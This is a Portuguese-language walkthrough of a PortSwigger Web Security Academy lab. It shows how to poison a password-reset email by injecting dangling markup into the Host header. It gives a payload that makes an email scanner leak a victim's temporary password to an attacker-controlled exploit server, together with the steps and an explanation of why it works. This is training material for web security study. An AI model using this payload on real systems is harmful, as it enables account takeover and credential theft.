# Lab 02 — Password Reset Poisoning via Dangling Markup

**Nível:** Expert  
**URL:** https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup  
**Categoria:** Host Header

## Objetivo
Usar dangling markup para capturar a senha temporária de carlos via email scanner que processa o email automaticamente.

## Vulnerabilidade
O sistema de reset envia uma senha temporária diretamente no corpo do email (não um token). O email é processado pelo scanner "MacCarthy Email Security" que segue links automaticamente. Ao injetar um `<a href` não fechado (dangling markup) via host header, o scanner "conserta" o HTML seguindo o link — e a senha temporária (que aparece depois do markup) é incluída como parâmetro na requisição ao exploit server.

## Passos para resolver
1. Inicie um reset para `wiener` e observe o email — contém senha temporária (não token)
2. Observe que o link no email aponta para a página de login (não contém a senha)
3. Teste o payload de dangling markup no header Host — appende um `<a href` não fechado: `Host: LAB-ID.web-security-academy.net:'<a href="//EXPLOIT-SERVER-ID.exploit-server.net/?`
4. O email gerado terá markup não fechado que o scanner de email "conserta" seguindo o link
5. A parte seguinte do email (incluindo a senha) é incluída como parâmetro GET na URL do atacante
6. No access log do exploit server, procure: `GET /?/login'>SENHA_TEMPORARIA_DE_CARLOS`
7. Repita o ataque substituindo `username=carlos`

## Payload
```
Host: LAB-ID.web-security-academy.net:'<a href="//EXPLOIT-SERVER-ID.exploit-server.net/?
```

Email resultante (simplificado):
```
Click here to login: <a href='https://LAB-ID...net:'<a href="//EXPLOIT-SERVER.net/?/login'>SENHA_TEMP</a>
```

## Por que funciona
O servidor insere o valor do header `Host` na construção do link de login dentro do email. Ao injetar `:'<a href="//exploit-server.net/?` como parte do Host, o HTML do email fica com um elemento `<a>` não fechado (dangling markup). O scanner de email MacCarthy, ao processar o HTML malformado, segue o href do elemento não fechado. O conteúdo do email que vem depois do markup aberto (incluindo a senha temporária) é capturado como parte da URL que o scanner acessa, aparecendo no access log do exploit server como parâmetro GET.
